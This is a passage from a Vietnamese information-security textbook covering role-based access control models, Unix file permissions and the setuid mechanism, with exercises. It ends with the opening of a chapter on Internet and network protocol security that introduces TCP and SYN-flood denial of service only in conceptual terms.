Thực tế ứng dụng của điều khiển truy nhập đã làm nảy sinh một tiếp cận thiết kế điều khiển truy nhập kiểu mới, có khả năng bám sát và phản ánh tốt hơn những đặc trưng khái quát của các hệ thống thông tin doanh nghiệp, đặc biệt là các hệ thống có nghiệp vụ riêng (ví dụ như doanh nghiệp ngân hàng tài chính). Theo tiếp cận này, việc cấp các quyền truy nhập, khai thác tài nguyên (permission) không trực tiếp hướng tới người sử dụng cuối mà hướng tới, lớp hay cụm những người sử dụng giống nhau trên phương diện nhiệm vụ, vai trò xử lý thông tin. Khái niệm mới vai trò (role) được đưa ra để khái quát tượng trưng cho một dạng, một lớp các nhiệm vụ xử lý tin. Dễ thấy trong một hệ thống doanh nghiệp đặc thù, người ta có thể đưa ra định nghĩa của một tập các vai trò cơ bản, bao phủ hết các dạng nghiệp vụ đặc thù mà mỗi người sử dụng có thể phải thực hiện. Tập các vài trò thường có kích thước nhỏ hơn tập người dùng cuối rất nhiều vì thường mỗi vai trò sẽ có một nhóm người dùng cuối được gán thuộc cho nó.
Như vậy ý tưởng cơ bản của tiếp cận mới này là sự định nghĩa của tập hợp các vai trò công việc cơ bản (thường mang nặng tính nghiệp vụ), tương ứng với mỗi vai trò là một dạng nhiệm vụ xử lý thông tin cơ bản, và việc ban phát quyền sử dụng, truy nhập tài nguyên đến các vai trò. Một người dùng cuối tuy không được ban phát quyền truy nhập một cách trực tiếp, nhưng vẫn được hưởng các quyền thích hợp do “ăn theo” những vai trò mà người dùng này được gán cho. Chú ý rằng một người dùng có thể có một hoặc nhiều vai trò khác nhau.
Mô hình mới này được goi là mô hình điều khiển truy nhập hướng vai trò (Role-
Based Access Control – RBAC). Cách tiếp cận của nó rất phù hợp với mô hình doanh nghiệp có nghiệp vụ đặc trưng, vì vậy các khái niệm của nó rất gần với trực giác, bám


**Bảng (nhận dạng tự động):**

| Security level | Subject | Object |
|---|---|---|
| Top Secret | Tamara | Personnel Files |
| Secret | Samuel | E-Mail Files |
| Confidential | Claire | Activity Logs |
| Unclassified | Ulaley | Telephone Lists |


![is-textbook trang 147](../assets/is-textbook/p0147.webp)


## Trang 148
<a id="p148"></a>

Cơ sở An toàn Thông tin – 2014
147 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội sát được các yêu cầu về quản lý sử dụng tài nguyên phản ánh đúng trách nhiệm, quyền hạn và năng lực của các dạng vị trí (vai trò) công việc trong doanh nghiệp.
Chú ý rằng trong RBAC, sự gắn quyền vào vai trò (role-permission assignment) thường là lâu dài, trong khi đó ở DAC sự gắn quyền trực tiếp đến người dùng cuối
(user-permission assignment) có thể mang tính ngắn hạn và thay đổi thường xuyên
(không bám sát đặc thù công việc, mà bám vào nhu cầu cụ thể có thể thay đổi hàng ngày). Vì vậy RBAC thể hiện hàng loạt các ưu điểm vì phù hợp hơn với quản lý trong hệ thống thông tin doanh nghiệp. Hiển nhiên, nó có khả năng diễn tả cao các chính sách tổ chức của doanh nghiệp: phân công theo vai trò là cơ sở cho sự sự tách biệt các nhiệm vụ cũng như tạo ra cơ chế đại diện ủy nhiệm. RBAC cũng hỗ trợ khả năng đảm bảo đặc quyền tối thiểu hợp lý (Least previledge) và khai quá hóa thông tin dữ liệu
(data abstraction). Đồng thời RBAC rất mềm dẻo và tiện lợi kinh tế cho việc đáp ứng nhanh các thay đổi về chính sách bảo mật. Một yêu cầu bảo mật mới sẽ chỉ dẫn đến thay đổi cách thức gán quyền truy nhập vào các vai trò, chứ không dẫn đến sự thay đổi cụ thể trực tiếp vào dữ liệu điều khiển người sử dụng.
Mô hình RBAC là độc lập với các mô hình DAC và MAC. Mô hình này là trung tính với chính sách (policy neutral): chính cách cấu hình các vai trò trong hệ thống sẽ xác định, thể hiện chính sách muốn áp đặt vào hệ thống. Không nên hiểu khái niệm vai trò (RBAC) là tương tự với nhóm người dùng (user group, RBAC). Nhóm người dùng đơn giản là một tập thể người dùng (cùng làm việc, hay cùng chia sẻ điều gì đó) nhưng mỗi người dùng vẫn có thể có các quyền khai thác khác nhau. Vai trò có thể coi là khái niệm trung gian giữa một tập các người dùng và một tập các quyền khai thác.
RBAC không phải là một mô hình đơn nhất mà được thực ra một tập hợp các mô hình phát triển ở mức độ khác nhau và có tính thừa kế. Đơn giản nhất là mô hình cơ bản RBAC0
(base model) mà mọi mô hình khác đều thừa kế các tính chất của nó. Mô hình RBAC1
, mô hình có sự phân cấp vai trò (role hierarchy), và mô hình RBAC2
, mô
hình có ràng buộc (constrainsts) đều thừa kế trực tiếp trên cơ sở RBAC0
. Ngoài ra mô
hình RBAC3
(consolidated model) là mô hình cao cấp hơn cả, thừa kế cả RBAC1 và
RBAC2
.


## Trang 149
<a id="p149"></a>

Cơ sở An toàn Thông tin – 2014
148 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 7.1: Các mô hình RBAC
7.5.1 Mô hình cơ sở RBAC0
Mô hình thể hiện sự tương tác vận động giữa tập U các người dùng (users), tập P các quyền truy nhập khai thác (permissions) và tập R các vai trò hay vị trí công việc.
Tập S các phiên làm việc (sessions) thể hiện nhiều khả năng đăng nhập khác nhau có thể xảy ra của một người dùng mà có nhiều vai trò khác nhau. Các ánh xạ
(assignments) thể hiện các tương tác và quan hệ giữa các tập này, qua đó cũng nói lên các chức năng của điều khiển truy nhập.
Hình vẽ 7.2: Mô hình RBAC0
Ánh xạ UA ⊆ U x R (User Assignment) thể hiện sự gắn người dùng vào các vai trò. Một vai trò có thể được gắn cho nhiều người dùng và một người dùng cũng có thể có nhiều vai trò (loại mũi tên trong hình vẽ thể hiện mối nhiều - nhiều này). Tích Đề- các U x R thể hiện tập tất cả các cặp phép gắn giữa 1 NSD và 1 vai trò có thể có; vì vậy, quan hệ UA chính là một tập hợp con của tập tích Đề-các này. Khái niệm một người dùng có nhiều vai trò là phù hợp với thực tế khi có nhiều người có khả năng làm việc kiêm nhiệm, đặc biệt là trường hợp quản lý kiêm nhiệm và quản lý làm thay vai trò nhân viên (khi thiếu người).
Ánh xạ PA⊆ P x R (Permission Assignment) thể hiện sự gắn quyền truy nhập cho các vai trò. Đây cũng là quan hệ nhiều-nhiều: một vai trò thì có nhiều quyền truy nhập (nhiều tài nguyên khác nhau, hoặc cùng một tài nguyên với nhiều loại quyền khác nhau) và đương nhiên, cùng một quyền truy nhập có thể cấp cho nhiều vai trò khác nhau.


![is-textbook trang 149](../assets/is-textbook/p0149.webp)


## Trang 150
<a id="p150"></a>

Cơ sở An toàn Thông tin – 2014
149 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Tập S của các phiên (sessions) thể hiện quan hệ một-nhiều giữa các NSD (users) với các vai trò (roles). Tại một phiên làm việc, một người sử dụng có thể lựa chọn một hoặc nhiều hơn các vai trò, trong số các vai trò mà NSD đã được gán qua UA. Khi một phiên được tạo với nhiều hơn một vai trò (của cùng một người sử dụng), tập các quyền truy nhập có thể khai thác tại phiên này chính bằng hợp của các quyền truy nhập được phép đối với mỗi vai trò. Chú ý rằng mỗi NSD có thể cùng đồng thời mở ra nhiều phiên làm việc khác nhau (có thể ở trên nhiều máy). Trong mô hình hình thức, hàm
Users: S→U được mô tả như là hàm trên tập các phiên, cho đầu ra là 1 NSD là chủ của một phiên cho trước. Còn hàm Roles: S → 2R được mô tả như hàm trên tập phiên mà cho đầu ra là tập các vai trò được gắn vào phiên (thông qua NSD chủ phiên). Thông qua các ánh xạ và hàm đã định nghĩa hình thức như trên, người ta có thể xác định được tập các quyền truy nhập ứng với mỗi phiên làm việc nào đó. Phiên nằm dưới điều khiển của NSD cho nên nó có thể được mở với bất kỳ tập vai trò là tập con của tập các vai trò đã gán cho NSD, và NSD cũng có thể thay đổi các vai trò này trong quá trình sử dụng phiên.
Chú ý rằng các quyền khai thác (permissions) chỉ được áp dụng cho các đối tượng dữ liệu tài nguyên chứ không áp dụng cho chính các đối tượng dữ liệu điều khiển truy nhập (theo mô hình RBAC). Chỉ có các đặc quyền của người quan trị mới có thể thực hiện sửa đổi cho các tập dữ liệu điều khiển U,R,S và P.
7.5.1 Mô hình cơ sở RBAC1
Mô hình này quan tâm đến sự tổ chức cấu trúc của các vai trò vốn dĩ không được xem xét trong RBAC0
: mô hình này chỉ coi các vai trò như một tập độc lập, trong khi thực tế cho thấy điều ngược lại, đặc biệt ở các doanh nghiệp có hệ thống nghiệp vụ chuyên môn. Để phản ánh thực tế tốt hơn, mô hình RBAC1 đưa ra khái niệm tổ chức phân cấp các vai trò trong đó các vai trò ở cấp cao hơn có thể thừa kế sự sử dụng các quyền truy nhập của các vai trò cấp dưới. Sự phân cấp cao thấp này được đưa ra dựa vào một quan hệ bán thứ tự được định nghĩa bằng một cách nào đó. Quan hệ bán thứ tự là quan hệ thỏa mãn 3 tính chất: phản xạ, truyền ứng và bắc cầu. Sơ đồ mô hình có sự khác biệt duy nhất so với sơ đồ RBAC0 là ở chỗ đưa vào dấu hiệu của sự phân cấp các vai trò, bản chất cũng là một quan hệ nhiều - nhiều trên chính tập R. Quan hệ phân cấp có hình thức ký hiệu sau: RH ⊆ R x R, trong đó sử dụng ký hiệu ≥ cho quan hệ bán thứ tự nói trên.


![is-textbook trang 150](../assets/is-textbook/p0150.webp)


## Trang 151
<a id="p151"></a>

Cơ sở An toàn Thông tin – 2014
150 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 7.3: Mô hình RBAC1
.
Ví dụ 7.8 Các vai trò liên quan đến cơ sở y tế có thể tổ chức thành cấu trúc phân cấp với sự thừa kế như sau: Nhân viên y tế → bác sĩ/y sĩ → bác sĩ đa khoa và bác sĩ chuyên khoa. Bác sĩ đa khoa và bác sĩ chuyên cao là bậc cao hơn có thừa kế từ bậc dưới là bác/y sĩ (có trình độ đại học), bậc này lại thừa kế từ cấp cơ sở là nhân viên y tế.
★
7.6 CASE STUDY: ĐIỀU KHIỂN TRUY NHẬP TRONG HỆ ĐIỀU
HÀNH UNIX
Trong hệ điều hành Unix và các hệ điều hành phát triển thừa kế (như Linux), điều khiển truy nhập có một thiết kế đặc thù, có thể nói là tương thích với mô hình
DAC và cài đặt ma trân truy nhập theo ACL (danh sách quyền truy nhập). Các khái niệm đối tượng quản lý của điều khiển truy nhập trong Unix là NSD (users), nhóm
(user groups), tiến trình (processes) và tệp (files). Mỗi đối tượng chủ thể đều có định danh (identity – ID) duy nhất, tương ứng là UID, GID, PID (cho mỗi NSD, nhóm và tiến trình). Các đối tượng tài nguyên mà sự truy nhập được điều khiển là files và các thư mục.
7.6.1 Tổ chức của các file dữ liệu và dữ liệu điều khiển
Các file tổ chức theo một cấu trúc phân cấp của các thư mục. Bản thân các thư mục cũng được xem như các file đặc biệt. Mặc dù các thư mục được tổ chức phân cấp
(dạng cây), quyền truy nhập các thư mục không có tính thừa kế. Chỉ có 3 quyền cơ bản để truy nhập dữ liệu file là đọc (Read), viết/sửa (Write) và thực hiên, chạy chương trình (Execute). Cũng 3 loại quyền truy nhập có thể áp dụng với thư mục (file đặc biệt) nhưng sẽ mang ý nghĩa thích hợp với thư mục:
- Đọc (Read): Xem danh sách các file trong thư mục
- Thực hiện (Execution): cho phép duyệt thư mục; chẳng hạn lệnh chuyển thư mục (chdir) sẽ yêu cầu quyền này mới có thể thực hiện được


![is-textbook trang 151](../assets/is-textbook/p0151.webp)


## Trang 152
<a id="p152"></a>

Cơ sở An toàn Thông tin – 2014
151 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Kết hợp của Viết và Thực hiện sẽ cho phép tạo và xóa file trong thư mục đã cho
- Khi truy nhập một file theo đường dẫn đầy đủ: cần có quyền thực hiện trong tất cả chuỗi thư mục đi theo đường dẫn này.
Như đã nói, cài đặt của dữ liệu điều khiển truy nhập (ma trận truy nhập) là phỏng theo mô hình danh sách truy nhập ACL. Các quyền truy nhập của mỗi đối tượng tài nguyên (file) được cất vào một cấu trúc dữ liệu đi kèm với mỗi file, gọi là i-node
(information node); cấu trúc này cũng còn lưu các thông tin thuộc tính khác của file.
Tuy nhiên cấu trúc này là đơn giản và khái quát hơn nhiều nếu so với dự liệu cột của ma trận truy nhập. Nó không cho phép cấp phát quyền truy nhập đến từng NSD mà chỉ theo 3 lớp cơ bản: người chủ (NSD có quyền làm chủ - owner), nhóm chủ và tất cả các
NSD khác.
Các quyền truy nhập một file (Đọc/Viết/Thực hiện) được lưu trữ bằng 3 bit
(permission bits), trong khi hệ điều hành chỉ cấp phát quyền truy nhập theo 3 phạm vi khác nhau nói trên; vì vậy mỗi i-node của một file sẽ chứa 9 bit cho thông tin quyền truy nhập. Cùng với 1 bit lưu trữ xác định file này là file thường hay thư mục, chúng làm nên nhóm 10 bit thuộc tính cơ bản của file vẫn được thông báo theo mỗi dòng thông tin file khi gọi lệnh xem thư mục của hệ điều hành. Cụ thể là, khi được hiện thị, danh sách thuộc tính sẽ có dạng “drwxr-xr-x”, trong đó:
- Vị trí đầu tiên sẽ hiện thị “d”, nếu đối tượng này là thư mục, ngược lại là ký hiệu -
- Ba vị trí tiếp (nhóm bit đầu tiên) thể hiện các quyền mà người chủ có thể thực hiện với đối tượng; ba vị trí giữa thể hiện quyền của nhóm chủ; ba vị trí cuối thể hiện quyền của tất cả NSD còn lại (public)
- Trong mỗi chuỗi 3 vị trí, vị trí đầu cho biết về quyền đọc (r), quyền viết (w) hay quyền thực hiện (x); ở mỗi vị trí đó, nếu không có quyền thì sẽ hiển thị ký hiệu -
7.6.2 Chủ thể, sự đại diện và đặc quyền
Khái niệm các quyền truy nhập (permission bits) cho ta biết về khả năng có thể truy nhập vào một file của một NSD, tuy nhiên trên thực tế các chủ thể của hành động truy nhập lại là các tiến trình (chứ không phải NSD). Vì vậy sẽ có một cơ chế ngầm là tiến trình sẽ kiểm tra để biết NSD mà nó đại diện và lấy quyền truy nhập từ đó. Tuy vậy, có một vấn đề khó khăn đặc thù ở đây là: sẽ giải quyết ra sao nếu chương trình thực hiện (tiến trình) được xây dựng để thực hiện một công việc nào đó mà đòi hỏi quyền truy nhập cao hơn quyền thực có của chủ thể thực hiên nó?
Một ví dụ điển hình ở đây là chương trình passwd, được xây dựng để giúp người sử dụng thay đổi mật khẩu của mình, và nó cần thực hiện cập nhật lên file lưu trữ các mật khẩu. Đây là dạng dữ liệu hệ thống, loại mà không thể được cho phép can thiệp bởi


## Trang 153
<a id="p153"></a>

Cơ sở An toàn Thông tin – 2014
152 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
NSD thông thường, mà chỉ truy nhập được bởi chủ thể có đặc quyền quản trị hệ thống
(root). Nhớ rằng dù sao thì passwd được tạo ra để cho người dùng thường sử dụng. Vì vậy Unix đã phải xây dựng thêm một cơ chế đặc biệt, nhằm giải quyết riêng khía cạnh đặc thù này của bài toán điều khiển truy nhập.
Cơ chế này cho phép mỗi tiến trình gắn với 3 định danh NSD (User ID) thay vì một duy nhất. Đó là: UID chủ (real UID, của người chủ thực hiện tiến trình), UID
(effective UID) và UID lưu cất trạng thái trước (saved UID). Các quyết định về điều khiển truy nhập đều thông qua UID hiệu lực mà giá trị của nó thông thường đặt là UID chủ, tuy nhiên có thể thay đổi trong những trường hợp ngoại lệ, ví dụ như trường hợp sử dụng passwd nói tới ở trên. Khi có sự thay đổi như vây, UID lưu cất sẽ được sử dụng để lưu trữ UID cũ hơn vì nó sẽ được quay lại sử dụng sao này (giống như cơ chế ngăn xếp). Tương tự, mỗi tiến trình cũng sẽ được gán với 3 định danh nhóm tương ứng
(GID chủ, hiệu lực và lưu cất).
Để giải quyết ngoại lệ nêu trên, Unix đưa ra một cờ (flag) gọi là setuid như một thuộc tính của tệp. Khi cờ này được đặt, tiến trình thực hiện sẽ có thể sử dụng đặc quyền cao hơn, mặc dù chỉ được gọi sử dụng bằng NSD mức thường. Cụ thể là khi được đặt, UID hiệu lực của tiến trình bị gọi sẽ được chuyển UID của người chủ của tệp
(tạo ra chương trình) chứ không phải là người gọi thực hiện. Cụ thể quá trình một tiến trình sử dụng các UID của nó như sau. Khi một tiến trình tạo thông qua lệnh folk (tạo tiến trình con như một bản sao của tiến trình mẹ), tiến trình con này sẽ thừa kế cả 3
UID từ tiến trình mẹ. Khi một tiến trình gọi tạo4 tiến trình mới bằng lệnh gọi thực hiện một file (exec), nếu file này không đặt cờ setuid thì tiến trình tạo ra vẫn thừa kế 3 UID, nếu không (cờ setuid đặt) thì UID hiệu lực của tiến trình sẽ được đặt bằng UID chủ của file trong khi UID lưu cất sẽ giữ giá trị UID chủ (là UID hiệu lực trước đó).
Trường hợp passwd (và tương tự) sẽ được giải quyết cụ thể như sau. Tệp passwd là sở hữu của người quản trị hệ thống (đặc quyền cao nhất root) và được đặt cờ setuid
(bit 1). Như vậy khi một tiến trình gọi thực hiện passwd, UID hiệu lực sẽ được đặt là root (chủ của passwd) trong thời gian tiến trình passwd hoạt động, và sẽ quay về UID trước khi passwd kết thúc. Nhờ đó mỗi NDS thường có thể đặt được mật khẩu của mình dù thao tác này liên quan đến việc cập nhật file hệ thống lưu trữ mật khẩu. Tuy nhiên cơ chế này cũng chính là một điểm yếu về an toàn cho hệ điều hành Unix nếu như cơ chế tạm mượn đặc quyền này bị lợi dụng.
4 Nhớ rằng việc một NSD gọi thực hiện một chương trình bản chất cũng là thông qua một tiến trình đang chạy (ví dụ: shell)


## Trang 154
<a id="p154"></a>

Cơ sở An toàn Thông tin – 2014
153 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Hãy đưa ra các mô tả thích hợp có thể dẫn xuất từ ma trân dưới đây (hệ thống này là gì? Hoạt động của các tiến trình như thế nào?) counter inc_ctr dec_ctr manager inc_ctr + dec_ctr -
Manager Call call call
2. Phân biết hai mô hình Access Control List và Capability List. Cho biết hệ điều hành Unix gần với mô hình nào hơn?
3. Trong mô hình điểu khiên truy nhập Bel-LaPadulla, có hai luật truy nhập cơ bản mà phát biểu ngắn gọn là “No read up” và “No
Write down”. Trình bày đầy đủ về 2 luật này và phân tích ý nghĩa của chúng
4. Hãy diễn giải mô hình điều khiển truy nhập đã được tóm tắt dưới đây:
- Security level is (clearance, category set) o ( Top Secret, { NUC, EUR, ASI } ) o ( Confidential, { EUR, ASI } ) o ( Secret, { NUC, ASI } )
- (A, C) dom (A′, C′) iff A′ ≤ A and C′ ⊆ C o (Top Secret, {NUC, ASI}) dom (Secret, {NUC}) o (Secret, {NUC, EUR}) dom (Confidential,{NUC, EUR}) o (Top Secret, {NUC}) ➢dom (Confidential, {EUR})
5. Phân tích làm sáng tỏ hai mệnh đề hình thức sau trong mô hình RBAC0
:
- roles(si
) ⊆ {r | (user(si
),r) ∈ UA}
- si
has permissions ∪ r∈roles(si)
{p | (p,r) ∈ PA}
6. Phân tích làm sáng tỏ hai mệnh đề hình thức sau trong mô hình RBAC1
:
- roles(si
) ⊆ {r | (∃r‟ ≥ r) [(user(si
),r‟) ∈ UA]}
- si
has permissions ∪ r∈roles(si)
{p | (∃r” ≤ r) [(p,r”) ∈ PA]}
7. Ý nghĩa của cờ SetUID được dùng cho các tệp trong hệ điều hành UNIX
8. Phân tích cơ chế điều khiển của hệ điều hành UNIX trên cơ sở tham chiếu các mô hình đã học.
9. Trong hệ điều hành UNIX, để có thể truy nhập một tệp bằng việc sử dụng đường dẫn đầy đủ của nó (trên cây thư mục), phải có điều kiện gì?


**Bảng (nhận dạng tự động):**

|  | counter | inc_ctr | dec_ctr | manager |
|---|---|---|---|---|
| inc_ctr | + |  |  |  |
| dec_ctr | - |  |  |  |
| Manager |  | Call | call | call |


![is-textbook trang 154](../assets/is-textbook/p0154.webp)


## Trang 155
<a id="p155"></a>

Cơ sở An toàn Thông tin – 2014
154 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
10. Một trường đại học muốn xây dựng một hệ thống thông tin đào tạo (theo học chế tín chỉ) trực tuyến với các chức năng cơ bản sau:
- Các chương trình đào tạo và các đề cương môn học (syllabus) được công bố online cho tất cả sinh viên + KVL (khách vãng lai). Nội dung chương trình đào tạo được cập nhật bởi các ban chủ nhiệm khoa tương ứng, nội dung đề cương môn học được cập nhật bởi giáo viên dạy tương ứng.
- Thông tin đề cương môn học chỉ được phép sửa đổi bởi giáo viên tương ứng soạn và trưởng bộ môn tương ứng.
- Thời khóa biểu các môn học tự chọn được xác định đầu mỗi học kỳ, nhưng chỉ giáo viên và sinh viên có thể xem (không với KVL).
- Sinh viên cần đăng nhập để có thể đăng ký môn học (tất nhiên sinh viên chỉ được phép truy nhập đúng phần dữ liệu của mình trong CSDL đăng ký này). Các giáo viên bình thường không xem được thông tin của sinh viên ngoài trừ các cố vấn học tập quản lý lớp học.
- Phụ trách kỹ thuật (IT) chỉ có thể sửa đổi dữ liệu điều khiển truy nhập, không thể thay đổi thông tin chương trình/đề cương của giáo viên, hay xem đăng ký của sinh viên …
Trả lời các câu hỏi sau:
a) Bạn hãy đề xuất một mô hình điều khiển truy nhập thích hợp cho hệ thông tin này, nêu ý tưởng thiết kế sơ bộ (có thể vận dụng một hoặc kết hợp 2,3 mô hình cơ bản đã học)
b) Với góc độ người sử dụng sinh viên, bạn nhìn thấy có những nguy cơ tấn công tiềm tàng nào đối với hệ thống: Nêu ra 2 loại nguy cơ cụ thể và trình bày ý tưởng giải pháp phòng tránh.
c) Để đảm bảo tính mật của thông tin đăng ký môn học khi truyền trên
Internet, hệ thống cần tạo một kênh mật mã mỗi lần sinh viên kết nối dịch vụ đăng ký. Bạn hãy đề xuất một gói giải pháp cụ thể (các công đoạn nhất định với các giao thức mật mã thực hiện tương ứng, điều kiện môi trường hỗ trợ cho chúng) có thể vận dụng hiệu quả cho hệ thống này.


## Trang 156
<a id="p156"></a>

Cơ sở An toàn Thông tin – 2014
155 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Phần III. Khảo sát một số lĩnh vực cụ thể trong thực tế
Chương VIII
AN TOÀN TRÊN INTERNET
Chương này sẽ trình bày một số chủ đề phổ biến xung quanh an toàn thông tin trên mạng Internet. An toàn mạng là một lĩnh vực rất rộng, bản thân các kiến thức cơ sở phổ biến trong lĩnh vực này cũng đủ làm nên một giáo trình; vì vậy sau phần tổng quan, chúng tôi sẽ chỉ lược chọn, tập trung trình bày một số vấn đề được quan tâm nhất
- An toàn giao thức mạng
- Bảo mật tầng IP: họ giao thức IP-SEC
- Bảo mật tầng TCP: họ giao thức SSL/TLS
- Phòng vệ cho hệ thống kết nối mạng
8.1 TỔNG QUAN
Chúng ta đã xem xét hàng loạt các vấn đề cơ bản của an toàn thông tin, đương nhiên hầu hết các vấn đề này và các giải pháp của chúng cũng sẽ là những chủ đề quan trọng trong an toàn mạng. Các mục tiêu của an toàn mạng máy tính cũng là các mục tiêu chung, tức là nhằm đảm bảo tính mật (confidentiality), tính nguyên vẹn và xác thực (integrity and authentication), cũng như tính sẵn sàng và khả dụng (availability).
Các vấn đề cơ bản mà chúng ta đã xem xét trong an toàn thông tin như bảo mật, xác thực, điều khiển truy nhập cũng nảy sinh từ những vấn đề ứng dụng của an toàn mạng và hệ thống kết nối mạng. Vì vậy trong chương này chúng ta sẽ chủ yếu tập trung vào xem xét hai chủ đề đặc trưng nhất của an toàn mạng mà trước đây chưa được quan tâm.
Đó là an toàn đối với giáo thức mạng và đối với các hệ thống kết nối mạng.
Liên lạc trên mạng được thực hiện thông qua các giao thức mạng rất đa dạng mà sự phối hợp và vai trò của chúng thường được thể hiện qua các mô hình kiến trúc, mà tổng quát nhất là mô hình OSI 7 tầng (hình vẽ 8.1). Mô hình này thể hiện rõ sự phân lớp về chức năng xử lý, trong đó các giao thức ở tầng thấp hơn cung cấp các dịch vụ cho các giao thức ở tầng cao hơn. Tầng thấp nhất là tầng Vật lý (Physical Layer), cung cấp các chức năng điều khiển thiết bị và kết nối tín hiệu giữa 2 máy. Tầng cao nhất là tầng Ứng dụng (Application Layer), cung cấp các chức năng giao tiếp trực tiếp với con


## Trang 157
<a id="p157"></a>

Cơ sở An toàn Thông tin – 2014
156 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội người, nhờ nó mà con người có thể làm việc với các tiện ích thân thiện. Các tầng ở giữa nâng cao dần sự “nhân hóa” từ tầng 1 lên đến tầng 7. Mô hình kiến trúc TCP/IP của Internet cũng được xây dựng trên cơ sở tham chiếu mô hình OSI mặc dù chỉ có 4 tầng chính. Nhìn chung các kiến trúc mô hình với mô tả chi tiết đều cho thấy những chức năng đa dạng và mối quan hệ phức tạp của các giao thức mạng. Tuy nhiên tất cả các mô hình kiến trúc khi mới được đưa ra (từ khá lâu) đã gần như bỏ quên vấn đề an toàn bảo mật hoặc ít nhất là không thực sự đưa nó vào trung tâm thiết kế. Lý do là các mô hình này đều hình thành từ trước hoặt từ thưở sơ khai của Internet, khi mà người ta còn chưa nhìn thấy được tầm phát triển, mức độ kết nối rộng, phổ biến toàn xã hội của
Internet; tức là chưa thể thấy được được ứng dụng trực tiếp to lớn của Internet vào các ngành kinh tế cũng như đời sống xã hội. Do đó các vấn đề mặt trái như phá hoại an ninh thông tin chưa được đặt ra một cách nghiêm chỉnh vào thời điểm đó. Vì vậy, dễ thấy việc xây dựng các cơ chế đảm bảo an toàn cho các giao thức mạng là một chủ đề lớn, có tầm quan trọng then chốt trong an toàn mạng.
Trong thuật ngữ “hệ thống kết nối mạng” chúng tôi muốn ám chỉ các hệ thống có giao diện kết nối với các mạng công cộng bên ngoài như mạng Internet ngày nay
(chứ không có nghĩa là hệ thống có các thành phần kết nối với nhau trong một mạng cục bộ, dù điều này thường cũng đúng). Dù nhiều hay ít, tồn tại của sự giao tiếp với bên ngoài sẽ tạo ra một diện tiếp xúc, bộc lộ thôn tin và cấu trúc, có thể bị kẻ địch ở ngoài thực hiện tấn công vào hệ thống, có thể thông qua các hình thức như xâm nhập để chiếm điều khiển và tài nguyên, lấy cắp thông tin, hay phá hủy hệ thống; hoặc tấn công để phong tỏa cắt rời khả năng dịch vụ của hệ thống đối với thế giới bên ngoài (tấn công từ chối-dịch vụ, Denial-of-Service - DOS). Để chống lại các tấn công nguy hiểm này, người ta đã đề xuất các cơ chế phòng vệ chính như Bức tường lửa, Hệ phát hiện chống xâm nhập (Intrusion Detection System – IDS), Hệ phát hiện và lọc gói tin tấn công DOS …
Nội dung chính của chương này là khảo sát các công cụ và phương pháp chính trong việc xây dựng cơ chế phòng vệ trong hai chủ đề chính về an toàn mạng, giao thức và hệ thống kết nối mạng.


## Trang 158
<a id="p158"></a>

Cơ sở An toàn Thông tin – 2014
157 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
8.2 AN TOÀN VỚI GIAO THỨC MẠNG
8.2.1 Khái niệm chung
Hình 8.1: Mô hình tham chiếu mạng OSI
Thực tế của vấn đề an ninh mạng ngày nay đã cho thấy các vấn đề an ninh, các thể loại tấn công là rất đa dạng, liên quan đến hầu hết các giao thức khác nhau. Hầu hết các giao thức đều được thiết kế từ buổi sơ khai của Internet, tức là chỉ tập trung vào hoàn thành chức năng công việc, chưa chú ý đến an toàn bảo mật như ngày nay. Hơn nữa các giao thức mạng quan trọng đều đã được cài đặt rộng rãi phổ biến trên toàn thế giới, vì vậy sự thay đổi nâng cấp để giải quyết an toàn thông tin càng khó khăn. Một giao thức đã được phổ biến rộng khắp thì rất khó cho ai đó có thể can thiệp đến phần lõi, do sự cần thiết phải có tính tương thích với cộng đồng chung. Chính vì thế các giải pháp phải thiên về cải tạo và bổ sung thêm bên ngoài, càng làm hệ thống thêm phức tạp và dễ nảy sinh các vấn đề an ninh mới.
Như đã nói, chương này không có tham vọng khảo sát theo chiều rộng của lĩnh vực an toàn mạng, mà sẽ chủ yếu khảo sát trọng điểm mang tính điển hình. Trong mục này chúng ta sẽ khảo sát các dạng tấn công liên quan đến một giao thức mạng phổ biến là giao thức TCP. Sự khảo sát tấn công DOS đối với giao thức TCP là điển hình, không những do tính phổ biến (chiếm 90% trong các khảo sát thực tê), mà nó cũng thể hiện nguyên lý tấn công chung, cũng tương tự như các dạng tấn công DOS ít phổ biến với


![is-textbook trang 158](../assets/is-textbook/p0158.webp)


## Trang 159
<a id="p159"></a>

Cơ sở An toàn Thông tin – 2014
158 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội các giao thức như ICMP, UDP, DNS). Các mục tiếp theo (8.3-4) ta sẽ khảo sát một số công cụ bảo mật quan trọng đang được ứng dụng phổ biến.
8.2.2 Tầng giao vận và tấn công DOS bằng dòng thác SYN
Giao thức tầng giao vận TCP (Tranmission Control Protocol) cung cấp dịch vụ tạo ra truyền tin hướng kết nối điểm-điểm (point-to-point, connection oriented) giữa các tiến trình của người sử dụng. Nói một cách hình tượng, giao thức này cho phép 2 tiến trình ở hai máy khác nhau trên Internet có thể tạo ra một liên kết logic kiểu “đường ống” (pipeline), đảm bảo sự vận chuyển tin cây và đúng thứ tự của luồng các gói tin giữa 2 bên, giống như một luồng nước được bơm truyền qua đường ống. Mặc dù trên thực tế các gói tin được chuyển đi một cách độc lập rời rạc, bằng những đường liên kết vật lý (route) khác nhau, việc sử dụng các kỹ thuật phản hồi ghi nhận
(acknowledgement), phát lại (retransmission), đồng hồ (timeout) … cho phép TCP tập hợp lại các gói tin theo đúng thứ tự, kiểm soát mất mát-phát lại, nhờ đó đảm bảo hình tượng “đường ống (một ví dụ điển hình về sự “nhân hóa”, dần hướng tới tầng ứng dụng).
